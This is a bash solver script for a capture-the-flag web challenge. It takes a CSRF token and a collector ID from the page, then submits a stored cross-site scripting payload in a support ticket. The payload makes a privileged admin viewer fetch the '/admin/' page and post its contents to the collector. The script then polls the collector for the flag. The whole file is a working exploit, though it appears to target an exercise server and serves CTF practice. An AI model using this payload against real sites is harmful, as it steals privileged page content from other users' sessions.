#!/usr/bin/env bash
# SPDX-License-Identifier: BSD-3-Clause
set -euo pipefail

DEFAULT_PORT="30028"
REMOTE_HOST="141.85.224.117"

usage() {
    echo "Usage: $0 local | remote | <ip> <port>" >&2
    exit 1
}

if [[ $# -eq 1 ]]; then
    case "$1" in
        local)
            HOST="127.0.0.1"
            PORT="${DEFAULT_PORT}"
            ;;
        remote)
            HOST="${REMOTE_HOST}"
            PORT="${DEFAULT_PORT}"
            ;;
        *)
            usage
            ;;
    esac
elif [[ $# -eq 2 ]]; then
    HOST="$1"
    PORT="$2"
else
    usage
fi

BASE_URL="http://${HOST}:${PORT}"
COOKIES="$(mktemp)"
trap 'rm -f "$COOKIES"' EXIT

PAGE="$(curl -sS -c "$COOKIES" -b "$COOKIES" "${BASE_URL}/")"

CSRF="$(printf '%s' "$PAGE" | grep -oE 'name="csrfmiddlewaretoken" value="[^"]+"' | head -n 1 | sed -E 's/.*value="([^"]+)"/\1/')"
COLLECTOR_ID="$(printf '%s' "$PAGE" | grep -oE '/c/[0-9a-f]{24}' | head -n 1 | sed 's|/c/||')"

if [[ -z "$CSRF" || -z "$COLLECTOR_ID" ]]; then
    echo "Failed to initialize session or extract collector ID." >&2
    exit 1
fi

PAYLOAD="<script>fetch('/admin/').then(r=>r.text()).then(t=>fetch('/c/${COLLECTOR_ID}',{method:'POST',body:t}));</script>"

HTTP_CODE="$(
    curl -sS -o /dev/null -w "%{http_code}" \
        -c "$COOKIES" -b "$COOKIES" \
        -X POST "${BASE_URL}/" \
        --data-urlencode "csrfmiddlewaretoken=${CSRF}" \
        --data-urlencode "name=NightShift" \
        --data-urlencode "content=${PAYLOAD}"
)"

if [[ "$HTTP_CODE" != "200" ]]; then
    echo "Ticket submission failed with HTTP ${HTTP_CODE}." >&2
    exit 1
fi

for _ in $(seq 1 15); do
    FLAG="$(curl -sS -b "$COOKIES" "${BASE_URL}/c/${COLLECTOR_ID}/view" | grep -oE 'SSS\{[^}]+\}' | head -n 1 || true)"
    if [[ -n "$FLAG" ]]; then
        echo "$FLAG"
        exit 0
    fi
    sleep 1
done

echo "Flag not found in collector." >&2
exit 1
